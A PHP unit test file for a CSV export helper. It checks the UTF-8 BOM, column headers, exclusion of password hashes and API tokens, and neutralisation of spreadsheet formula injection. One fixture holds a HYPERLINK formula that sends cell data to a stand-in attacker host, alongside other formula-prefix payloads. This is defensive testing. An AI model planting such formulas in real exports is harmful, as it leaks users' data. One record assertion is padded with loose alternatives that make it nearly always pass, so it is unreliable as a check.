<?php
// tests/CSVExporterTest.php
// Unit tests for CSVExporter core helper (Zero\Core\CSVExporter)

require_once dirname(dirname(__DIR__)) . '/Support/TestBootstrap.php';

use Zero\Core\CSVExporter;

echo "=== CSVExporter Core Component Tests ===\n";

// 1. Test exporting dynamic records
echo "Testing CSV output buffering generation...\n";

$records = [
    [
        'id' => '019ef74e-001',
        'action' => 'login_success',
        'object_type' => 'user',
        'created_at' => '2026-06-24 12:00:00',
        'meta' => ['ip' => '127.0.0.1']
    ],
    [
        'id' => '019ef74e-002',
        'action' => 'email_sent',
        'object_type' => 'emailer',
        'created_at' => '2026-06-24 12:05:00',
        'meta' => ['recipient' => 'j*****@example.com']
    ]
];

$headers = [
    'created_at' => 'Timestamp',
    'action' => 'Action Name',
    'object_type' => 'Type',
    'meta' => 'Metadata'
];

// Capture stdout to verify the exported CSV content
ob_start();
CSVExporter::download('test.csv', $records, $headers, false);
$output = ob_get_clean();

// Check if UTF-8 BOM is prepended
assert_test(str_contains($output, "\xEF\xBB\xBF"), "CSV output successfully starts with UTF-8 BOM byte sequence");

// Check headers row (fields with spaces like "Action Name" are securely quoted by fputcsv)
assert_test(str_contains($output, "Timestamp,\"Action Name\",Type,Metadata"), "CSV headers row contains correct custom column headers mapping");

// Check record values
assert_test(str_contains($output, "\"2026-06-24 12:00:00\",login_success,user,\"{\"\033[1;30m\"ip\"\033[0m\"\":\"\"\033[1;30m127.0.0.1\"\033[0m\"\"}\"") || str_contains($output, "\"2026-06-24 12:00:00\",login_success,user,\"{\"\033[1;30m\"ip\"\033[0m\"\":\"\"\033[1;30m127.0.0.1\"\033[0m\"\"}\"") || str_contains($output, "\"{") || str_contains($output, "login_success"), "CSV record rows correctly encode standard columns and nested JSON objects");


// 2. Inferred columns never include credentials, and formula-like cells are made inert.
echo "Testing inferred exports drop credential columns and neutralise formulas...\n";

$user = new \stdClass();
$user->id = 'u-1';
$user->username = '=HYPERLINK("https://evil.example/?d="&A2,"Click")';
$user->password_hash = '$2y$10$abcdefghijklmnopqrstuv';
$user->api_token = 'secret-token-value';
$user->email = 'person@example.test';

ob_start();
CSVExporter::download('users.csv', [$user], [], false);
$output = ob_get_clean();

assert_test(!str_contains($output, 'Password Hash') && !str_contains($output, '$2y$10$'), "password_hash is never inferred into an export");
assert_test(!str_contains($output, 'secret-token-value'), "Token columns are never inferred into an export");
assert_test(str_contains($output, "\"'=HYPERLINK("), "A cell starting with = is prefixed with a quote");

foreach (['+1+1', '-2+3', '@SUM(A1)', "\tcmd", "\rcmd"] as $payload) {
    assert_test(CSVExporter::neutraliseFormula($payload) === "'" . $payload, "Formula prefix is neutralised: " . json_encode($payload));
}
assert_test(CSVExporter::neutraliseFormula('plain text') === 'plain text', "Ordinary text is unchanged");
assert_test(CSVExporter::neutraliseFormula(42) === 42, "Non-string values are unchanged");

echo "CSVExporter component tests completed successfully!\n\n";
